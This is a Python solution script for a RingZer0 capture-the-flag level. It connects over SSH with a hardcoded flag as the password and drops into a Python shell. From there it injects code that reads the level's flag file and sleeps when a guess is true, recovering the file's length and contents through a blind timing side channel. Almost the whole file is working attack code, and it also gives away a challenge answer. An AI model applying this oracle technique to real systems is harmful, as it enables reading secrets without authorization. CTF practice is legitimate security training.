#!/usr/bin/env python3
import os
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10220
USER = "level3"
PASSWORD = "FLAG-a78i8TFD60z3825292rJ9JK12gIyVI5P"
SLEEP_TRUE = 2.2
THRESHOLD = 1.25


def read_some(chan, timeout=0.4):
    end = time.time() + timeout
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.12
        time.sleep(0.025)
    return "".join(chunks)


def timed_expr(expr):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    read_some(chan, 1.0)
    chan.send("python3\n")
    read_some(chan, 0.8)
    code = """
import time
f=open('/home/level3/flag.txt').read().strip()
time.sleep(%r if (%s) else 0)
raise SystemExit
""" % (SLEEP_TRUE, expr)
    t0 = time.monotonic()
    chan.send(code + "\n")
    seen = ""
    deadline = time.monotonic() + SLEEP_TRUE + 5
    while time.monotonic() < deadline:
        seen += read_some(chan, 0.2)
        if "Command executed" in seen:
            break
    elapsed = time.monotonic() - t0
    chan.close()
    client.close()
    return elapsed, elapsed >= THRESHOLD


def main():
    nonce = os.environ.get("NONCE", "manual")
    print("NONCE=%s" % nonce)
    for n in range(0, 16):
        elapsed, truth = timed_expr("len(f)>%d" % n)
        print("LEN_GT_%02d elapsed=%.2f truth=%s" % (n, elapsed, truth), flush=True)
    for pos, ch in [(0, "F"), (1, "L"), (2, "A"), (3, "G"), (4, "-"), (5, "m"), (6, "F"), (7, "w"), (8, "}")]:
        elapsed, truth = timed_expr("len(f)>%d and f[%d]==%r" % (pos, pos, ch))
        print("CHAR_%02d_%s elapsed=%.2f truth=%s" % (pos, ch, elapsed, truth), flush=True)


if __name__ == "__main__":
    main()
